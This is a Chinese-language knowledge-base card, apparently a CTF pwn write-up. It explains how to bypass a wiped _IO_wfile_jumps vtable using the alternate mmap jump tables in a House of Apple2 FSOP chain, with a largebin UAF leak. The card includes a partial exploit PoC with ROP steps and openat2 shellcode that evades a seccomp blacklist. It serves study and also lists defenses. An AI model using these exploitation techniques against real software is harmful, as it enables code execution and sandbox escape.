---
id: binary-pwn-heap-wfile-jumps-wiped-mmap-vtable-apple2-openat2-orw
title: _IO_wfile_jumps 被程序清零后的 House of Apple2：改用 _IO_wfile_jumps_mmap/_maybe_mmap 跳表，大块 UAF + largebin 泄密后 mprotect + openat2 ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: heap-wfile-jumps-wiped-mmap-vtable-house-of-apple2-openat2-orw
tags:
- pwn
- heap
- fsop
- house-of-apple2
- io-wfile-jumps
- largebin
- uaf
- seccomp
- openat2
- orw
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1128
  verified_at: '2026-12-13T07:16:31+08:00'
  notes: 已通读原文与13图核对：add尺寸(0x500,0x5ff]、delete UAF、show越界写size-0x300、secret memset0x300清零_IO_wfile_jumps（图08表项全0）、_IO_wfile_jumps_mmap/_maybe_mmap的+0x18均指向_IO_wfile_overflow（图09/10）、libc+0x217000、svcudp_reply+26 gadget、seccomp禁open/execve/openat放行openat2(437)、mprotect+read+jmp rsi均与原文exp一致。dedup_review成立：全库仅本卡覆盖mmap替代跳表（grep确认），10张related均为标准apple2非同链。
url: /docs/binary/pwn/heap/binary-pwn-heap-wfile-jumps-wiped-mmap-vtable-apple2-openat2-orw/
draft: false
kb_aliases:
- 替代 _IO_wfile_jumps 跳表
- _IO_wfile_jumps_mmap
- _IO_wfile_jumps_maybe_mmap
- wfile 跳表清零
- House of Apple2 变体
- largebin UAF 泄 heap/libc
- seccomp openat 禁用改用 openat2
---

## 一句话结论

当程序在运行中把 libc 的 `_IO_wfile_jumps` 跳表内容整体清零、让标准 House of Apple2 失去 vtable 时，libc 里仍有布局相同、`+0x18` 槽同样指向 `_IO_wfile_overflow` 的 `_IO_wfile_jumps_mmap` 与 `_IO_wfile_jumps_maybe_mmap` 两张跳表；把伪造 `_IO_FILE` 的 vtable 换成它们之一即可继续走 `_IO_wfile_overflow → _IO_wdoallocbuf → _IO_WDOALLOCATE → *(wide_vtable+0x68)` 拿到控制流，配合大块 UAF 的 largebin 泄密与 mprotect/`openat2` ORW 读出 flag。

## 原理

- **程序面**：菜单堆题提供 add/delete/edit/show/secret 五个功能。add 只接受 (0x500, 0x5ff] 的请求（≤0x500 时打印 “what?” 并直接跳过分配），分配的是大块，天然适合 largebin；delete 只 `free` 不置空，留下 UAF；show 以 `write(1, chunk, 申请大小-0x300)` 输出，越过实际数据泄露堆内残留。
- **泄密**：`add(0x548); add(0x548); add(0x538); delete(1); add(0x558); delete(3); show(1)`——0x558 的新块从已释放大块的 unsorted/largebin 中切分，残留的 `fd/bk` 与 `fd_nextsize` 被 UAF show 一并输出，分别给出 libc 与 heap 基址（示例偏移 `libc-0x21b120`、`heap-0x1950`）。
- **程序主动破坏 FSOP 跳表**：secret 功能从 stdin 相关字段取出一个地址，页对齐后 `mprotect(...,3)` 改为可写、`memset(0x300)` 清零、再改回只读；动调确认被清掉的区域正是 libc 的 `_IO_wfile_jumps` 跳表（gdb 中其 +0、+64、+128 处表项全部变为 `0x0`）。正常 House of Apple2 依赖该跳表，直接使用会在 `_IO_wfile_overflow` 槽取到 0。
- **替代跳表**：在 libc 中搜索指向 `_IO_wfile_overflow` 的指针，会命中 `_IO_wfile_jumps_mmap+0x18` 与 `_IO_wfile_jumps_maybe_mmap+0x18`。两张表的布局与 `_IO_wfile_jumps` 一致（`+0x18` 为 `_IO_wfile_overflow`，其后为 `_IO_wfile_underflow_mmap`、`_IO_wdefault_*`、`_IO_wfile_doallocate` 等），且没有被程序的 memset 覆盖，因此可原样作为伪造 FILE 的 vtable 指针（示例 libc 偏移 0x217000）。
- **House of Apple2 调用链**：`_IO_flush_all_lockp` 遍历 `_IO_list_all` 时对 fake FILE 调 `_IO_OVERFLOW`，经 `_IO_wfile_overflow → _IO_wdoallocbuf → _IO_WDOALLOCATE` 最终执行 `*(fp->_wide_data->_wide_vtable + 0x68)(fp)`。把该槽填 `svcudp_reply+0x1a/26` 一类 magic gadget（`mov rbp, [rdi+0x48]; mov rax, [rbp+0x18]; leave/ret`），`fp+0x48` 指向堆上 ROP 区即可栈迁移。
- **挂链与触发**：UAF edit 把伪造 FILE 与 largebin 的 `bk_nextsize` 写成 `_IO_list_all-0x20`；随后 `add(0x568)/add(0x538)` 触发 largebin 摘链，把伪造 FILE 地址写进 `_IO_list_all` 附近，程序退出/stdio flush 时触发上述调用链。
- **沙箱**：seccomp 黑名单 KILL 掉 `open`、`openat`、`execve`，但放行 `openat2`（x86-64 编号 437）。ROP 只做 `mprotect(heap,0x3000,7)` 与 `read` 读入一段 shellcode 后 `jmp rsi`；shellcode 用 `openat2(AT_FDCWD, "./flag", &open_how{0}, 0x18)` 打开文件再 read/write 输出。

## 触发条件

- 堆题存在大块（0x500+）分配与 free 后不置空的 UAF，且 show/edit 能以超过实际写入长度的方式读写。
- 能泄露 libc 与 heap 基址（largebin/unsorted bin 残留或类似）。
- 目标 glibc 中 `_IO_wfile_jumps` 与 `_IO_wfile_jumps_mmap/_maybe_mmap` 同时存在（常见 2.31–2.35 等版本），且程序/防护会破坏其中一张表。
- 有可触发 stdio flush 的退出路径，seccomp 允许 `mprotect` 且存在未被禁用的文件打开系统调用（如 `openat2`）。

## 利用步骤

1. 逆出菜单与漏洞：确认 add 的尺寸区间、delete 的 UAF、show 的越界读长度、secret 功能对跳表内存的 memset。
2. 布置 largebin 并泄密：`add(0x548)×2 + add(0x538)`，`delete(1)` 后 `add(0x558)` 切分，`delete(3)`，`show(1)` 读出 libc 与 heap 指针。
3. 动态确认跳表被清零：gdb 查看 `_IO_wfile_jumps` 表项为 0；在 libc 中搜索 `_IO_wfile_overflow` 指针，定位 `_IO_wfile_jumps_mmap`/`_IO_wfile_jumps_maybe_mmap`。
4. 构造 fake FILE：`_wide_data` 指向堆上受控区，`_wide_vtable` 的 `+0x68` 槽填 magic gadget，vtable 字段填替代跳表地址；把 `bk_nextsize` 设为 `_IO_list_all-0x20` 以完成 largebin 挂链。
5. 通过 UAF edit 写入 fake FILE 与 ROP 链；`add` 触发 largebin 摘链，使 `_IO_list_all` 指向伪造 FILE。
6. 程序退出/刷新 stdio 时触发 `_IO_wfile_overflow` 链与 magic gadget，栈迁移到 ROP：`mprotect(heap,0x3000,7)` → `read` 读入 shellcode → `jmp rsi`。
7. shellcode 用 `openat2`（SYS_openat2=437）打开 `./flag`，read/write 打印；避开被 KILL 的 `open/openat/execve`。

## PoC

```python
add(0x548); add(0x548); add(0x538)
delete(1); add(0x558); delete(3); show(1)
libc_base = u64(p.recv(6).ljust(8, b'\x00')) - 0x21b120
heap_base = u64(p.recv(6).ljust(8, b'\x00')) - 0x1950

# _IO_wfile_jumps 已被程序 memset 清零，改用布局相同的 _IO_wfile_jumps_mmap
wfile = libc_base + 0x217000
magic = libc_base + <svcudp_reply+0x1a/26 偏移>
orw_addr = heap_base + 0x1b88

pay  = <伪造 largebin 字段：bk_nextsize = _IO_list_all-0x20>
pay += <fake FILE：_wide_data -> 受控堆区, vtable = wfile>
pay += <wide_vtable[0x68] = magic, fp+0x48 = orw_addr>
pay += <ROP: pop rdi; heap_base; pop rsi; 0x3000; pop rdx; 7; mprotect; read(shellcode); jmp rsi>
edit(1, pay)
add(0x568); add(0x538)   # 触发 largebin 摘链，伪造 FILE 挂入 _IO_list_all

p.send(asm('''
    mov rax, 0x67616c662f2e   # "./flag"
    push rax
    mov rdi, -100             # AT_FDCWD
    mov rsi, rsp
    push 0; push 0; push 0    # struct open_how{0}
    mov rdx, rsp
    mov r10, 0x18
    push 437                  # SYS_openat2
    pop rax
    syscall
    ... read/write ...
'''))
```

说明：偏移与 fake FILE 字段布局按原文 exp 整理为结构示意（原链依赖题目 libc 版本），未复跑。

## 变体与关联

- 变体：`_IO_wfile_jumps` 被破坏时也可考虑 `_IO_wfile_jumps_mmap` 之外的其它含 `_IO_wfile_overflow` 的跳表、或改用 `_IO_str_jumps`/`setcontext` 类落点；若 seccomp 放行 `open` 则 shellcode 可直接用 open。
- 关联：House of Apple2 基础链见 [[binary-pwn-heap-edit-oob-freed-largebin-house-of-apple2-orw]]、[[binary-pwn-heap-house-of-apple-2-stderr-fsop]]、[[binary-pwn-heap-aes-key-known-then-largebin-io-list-all-house-of-apple2-orw]]；openat2 沙箱绕过见 [[binary-pwn-sandbox-escape-seccomp-openat2-pipe-splice]]。
- 边界：若两张 mmap 跳表也被抹除、libc 版本不含它们、或 seccomp 连 `openat2` 一并禁用，则需另找 vtable/文件打开原语。

## 检测与防御

- 堆题/真实程序：free 后置空指针、show 使用真实写入长度、限制 edit 长度；对关键 libc 跳表只读保护并不能阻止 FSOP，需从根本上避免 UAF/任意写。
- seccomp 黑名单应覆盖 `openat2` 等兼容系统调用；按系统调用号白名单而非黑名单过滤。
- 分析侧：FSOP 前先确认 `_IO_wfile_jumps` 是否被改写/清零；可用 `search` 在 libc 找其它含 `_IO_wfile_overflow` 的跳表作为备选。
